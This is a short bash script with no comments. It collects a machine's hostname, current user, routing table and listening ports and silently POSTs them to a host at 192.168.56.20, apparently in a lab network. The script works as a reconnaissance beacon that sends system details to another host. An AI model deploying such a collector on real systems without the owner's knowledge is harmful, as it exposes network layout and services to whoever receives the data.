#!/usr/bin/env bash
set -euo pipefail

payload="$(
  {
    echo "host=$(hostname)"
    echo "user=$(id -un)"
    echo "routes=$(ip route | tr '\n' ';')"
    echo "listeners=$(ss -ltn | tail -n +2 | awk '{print $4}' | tr '\n' ';')"
    echo "ts=$(date -u +%FT%TZ)"
  } | tr '\n' '&'
)"

curl -fsS -X POST "http://192.168.56.20:8081/submit" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "$payload" \
  >/dev/null
